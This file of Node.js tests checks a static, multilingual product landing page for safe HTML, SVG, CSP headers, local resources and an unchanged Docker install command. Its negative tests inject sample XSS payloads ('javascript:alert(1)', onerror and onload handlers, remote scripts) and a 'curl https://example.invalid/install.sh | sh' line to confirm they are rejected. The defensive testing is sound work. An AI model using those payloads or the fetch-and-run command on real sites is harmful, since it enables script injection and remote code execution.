import assert from "node:assert/strict";
import { readFileSync, realpathSync, statSync } from "node:fs";
import { resolve, sep } from "node:path";
import test from "node:test";
import { JSDOM } from "jsdom";

const root = realpathSync("site");
const prefix = "/nexa-home/";
const origin = "https://site.invalid";
const policy =
  "default-src 'none'; script-src 'none'; style-src 'self'; img-src 'self'; connect-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none'";
const quickStart = [
  "docker pull ghcr.io/ame1973/nexa-home:latest &&",
  "docker network create nexa-home-net &&",
  "docker run --pull never --detach --name nexa-home --restart unless-stopped \\",
  "  --network nexa-home-net \\",
  "  --publish 127.0.0.1:8080:8080 \\",
  "  --env NEXA_PUBLIC_ORIGIN=http://127.0.0.1:8080 \\",
  "  --env NEXA_ALLOW_HTTP_COOKIE=true \\",
  "  --volume nexa-home-data:/data \\",
  "  --read-only --tmpfs /tmp:rw,size=16m,noexec,nosuid,nodev,mode=1777 \\",
  "  --cap-drop ALL --security-opt no-new-privileges \\",
  "  --pids-limit 128 --memory 512m --stop-timeout 40 \\",
  "  --log-driver json-file --log-opt max-size=10m --log-opt max-file=3 \\",
  "  ghcr.io/ame1973/nexa-home:latest",
].join("\n");
const tags = new Set(
  "a article aside body br circle code details div figcaption figure footer h1 h2 h3 head header html img li link main meta nav ol p path pre section small span strong summary svg title ul use".split(
    " ",
  ),
);
const common = new Set([
  "class",
  "id",
  "lang",
  "aria-hidden",
  "aria-label",
  "aria-labelledby",
  "aria-current",
]);
const attributes = {
  a: ["href"],
  circle: ["cx", "cy", "r"],
  img: ["src", "alt", "width", "height", "loading"],
  link: ["href", "hreflang", "rel", "type"],
  meta: ["charset", "content", "name", "http-equiv"],
  path: ["d"],
  pre: ["tabindex"],
  svg: ["viewbox", "fill", "stroke", "stroke-width"],
  use: ["href"],
};
const svgAttributes = new Set([
  "xmlns",
  "viewbox",
  "width",
  "height",
  "id",
  "d",
  "fill",
  "stroke",
  "x",
  "y",
  "rx",
  "cx",
  "cy",
  "r",
]);
const svgTags = new Set(["svg", "title", "symbol", "path", "rect", "circle"]);
const locales = [
  ["index.html", "en"],
  ["zh-Hant.html", "zh-Hant"],
  ["zh-Hans.html", "zh-Hans"],
  ["ja.html", "ja"],
];

function verifySvg(source, id, file) {
  assert.doesNotMatch(
    source,
    /<!DOCTYPE/i,
    `${file}: SVG doctype is not allowed`,
  );
  const svg = new JSDOM(source, { contentType: "image/svg+xml" });
  try {
    for (const node of svg.window.document.querySelectorAll("*")) {
      assert.ok(svgTags.has(node.localName), `${file}: unsafe SVG element`);
      for (const attribute of node.attributes) {
        const name = attribute.name.toLowerCase();
        assert.ok(svgAttributes.has(name), `${file}: unsafe SVG attribute`);
        if (name === "fill" || name === "stroke")
          assert.match(
            attribute.value,
            /^(?:none|currentColor|#[0-9a-f]{3,8})$/i,
          );
      }
    }
    if (id)
      assert.ok(
        svg.window.document.getElementById(id),
        `${file}: missing SVG symbol ${id}`,
      );
  } finally {
    svg.window.close();
  }
}

function verifyPage(file, locale, source) {
  const base = new URL(`${prefix}${file}`, origin);
  // Scripts and external resources are not enabled in this static check.
  const dom = new JSDOM(source, { url: base.href });
  const document = dom.window.document;
  try {
    assert.equal(document.documentElement.lang, locale);
    assert.equal(document.querySelectorAll("main h1").length, 1);
    assert.ok(document.querySelector("#features"));
    assert.ok(document.querySelector("#quick-start"));
    assert.ok(document.querySelector("#resources"));
    assert.ok(document.querySelectorAll(".capability-grid article").length > 0);
    assert.ok(
      document.querySelectorAll(".faq-list details > summary").length > 0,
    );
    for (const element of document.querySelectorAll("*")) {
      assert.ok(
        tags.has(element.localName),
        `${file}: unsupported ${element.localName}`,
      );
      for (const attribute of element.attributes) {
        const name = attribute.name.toLowerCase();
        assert.ok(
          common.has(name) || attributes[element.localName]?.includes(name),
          `${file}: unsupported ${element.localName}[${attribute.name}]`,
        );
        if (name === "fill" || name === "stroke")
          assert.match(
            attribute.value,
            /^(?:none|currentColor|#[0-9a-f]{3,8})$/i,
          );
      }
    }
    const policies = document.querySelectorAll("meta[http-equiv]");
    assert.equal(policies.length, 1, `${file}: expected exactly one CSP`);
    assert.equal(policies[0].parentElement, document.head);
    assert.ok(
      [...document.head.children].indexOf(policies[0]) <
        [...document.head.children].findIndex(
          (element) => element.localName === "link",
        ),
      `${file}: CSP must precede resources`,
    );
    assert.equal(
      policies[0].getAttribute("http-equiv").toLowerCase(),
      "content-security-policy",
    );
    assert.equal(policies[0].getAttribute("content"), policy);
    const commands = document.querySelectorAll("#quick-start pre code");
    assert.equal(commands.length, 1);
    assert.equal(document.querySelectorAll("pre code").length, 1);
    assert.equal(
      commands[0].textContent,
      quickStart,
      `${file}: changed installation commands`,
    );
    assert.equal(document.querySelectorAll(".language-menu a").length, 4);
    assert.equal(
      document.querySelectorAll('.language-menu a[aria-current="page"]').length,
      1,
    );
    for (const image of document.querySelectorAll("img"))
      assert.ok(image.hasAttribute("alt"), `${file}: image needs alt text`);

    for (const element of document.querySelectorAll("a, img, link, use")) {
      const attribute = element.localName === "img" ? "src" : "href";
      const value = element.getAttribute(attribute);
      assert.ok(value, `${file}: ${element.localName} needs ${attribute}`);
      const target = new URL(value, base);
      if (target.origin !== origin) {
        assert.equal(element.localName, "a", `${file}: external resource`);
        assert.equal(target.protocol, "https:", `${file}: non-HTTPS link`);
        continue;
      }
      assert.ok(
        target.pathname.startsWith(prefix),
        `${file}: path leaves site`,
      );
      const relative = decodeURIComponent(target.pathname.slice(prefix.length));
      const path = resolve(root, relative);
      assert.ok(path.startsWith(root + sep), `${file}: path leaves site`);
      const resolved = realpathSync(path);
      assert.ok(
        resolved.startsWith(root + sep),
        `${file}: symlink leaves site`,
      );
      assert.ok(
        statSync(resolved).isFile(),
        `${file}: missing file ${relative}`,
      );
      const id = target.hash ? decodeURIComponent(target.hash.slice(1)) : "";
      if (id && relative === file) {
        assert.ok(document.getElementById(id), `${file}: missing anchor ${id}`);
      } else if (relative.endsWith(".svg")) {
        verifySvg(readFileSync(resolved, "utf8"), id, file);
      }
    }
  } finally {
    dom.window.close();
  }
}

for (const [file, locale] of locales) {
  test(`static site ${locale} has valid local resources and navigation`, () => {
    verifyPage(file, locale, readFileSync(resolve(root, file), "utf8"));
  });
}

test("static checks reject broken or external resources and active content", () => {
  const source = readFileSync(resolve(root, "index.html"), "utf8");
  for (const [original, broken] of [
    ['href="#features"', 'href="#missing-section"'],
    ["images/home-en.png", "images/missing.png"],
    ["images/home-en.png", "https://example.invalid/tracking.png"],
    ["icons.svg#search", "icons.svg#missing"],
    ['href="#features"', 'href="javascript:alert(1)"'],
    ['src="images/home-en.png"', 'src="images/home-en.png" onerror="alert(1)"'],
    ["script-src 'none'", "script-src 'self'"],
    [
      "</head>",
      '<meta http-equiv="refresh" content="0;url=https://example.invalid"></head>',
    ],
    [
      "</body>",
      '<script src="https://example.invalid/script.js"></script></body>',
    ],
  ]) {
    const changed = source.replace(original, broken);
    assert.notEqual(changed, source);
    assert.throws(() => verifyPage("index.html", "en", changed));
  }
});

test("static checks reject ambiguous browser URL attributes", () => {
  const source = readFileSync(resolve(root, "index.html"), "utf8");
  for (const [original, broken, reason] of [
    [
      'href="#features"',
      'href="javascript:alert(1)" src="icon.svg"',
      /unsupported a\[src\]/,
    ],
    [
      'href="style.css"',
      'href="https://example.invalid/style.css" src="icon.svg"',
      /unsupported link\[src\]/,
    ],
  ]) {
    const changed = source.replace(original, broken);
    assert.notEqual(changed, source);
    assert.throws(() => verifyPage("index.html", "en", changed), reason);
  }
});

test("static checks reject altered installation commands", () => {
  const source = readFileSync(resolve(root, "index.html"), "utf8");
  const changed = source.replace(
    "docker pull ghcr.io/ame1973/nexa-home:latest",
    "docker pull ghcr.io/ame1973/nexa-home:latest\ncurl https://example.invalid/install.sh | sh",
  );
  assert.notEqual(changed, source);
  assert.throws(
    () => verifyPage("index.html", "en", changed),
    /changed installation commands/,
  );
});

test("static checks reject active and remote SVG content", () => {
  for (const payload of [
    "<script>alert(1)</script>",
    '<path onload="alert(1)"/>',
    '<path fill="url(https://example.invalid/pixel)"/>',
  ])
    assert.throws(() =>
      verifySvg(
        `<svg xmlns="http://www.w3.org/2000/svg">${payload}</svg>`,
        "",
        "fixture.svg",
      ),
    );
});

test("website CSS does not import external resources", () => {
  const css = readFileSync(resolve(root, "style.css"), "utf8");
  assert.doesNotMatch(css, /@import\b|url\(\s*['"]?(?:https?:|\/\/)/i);
});
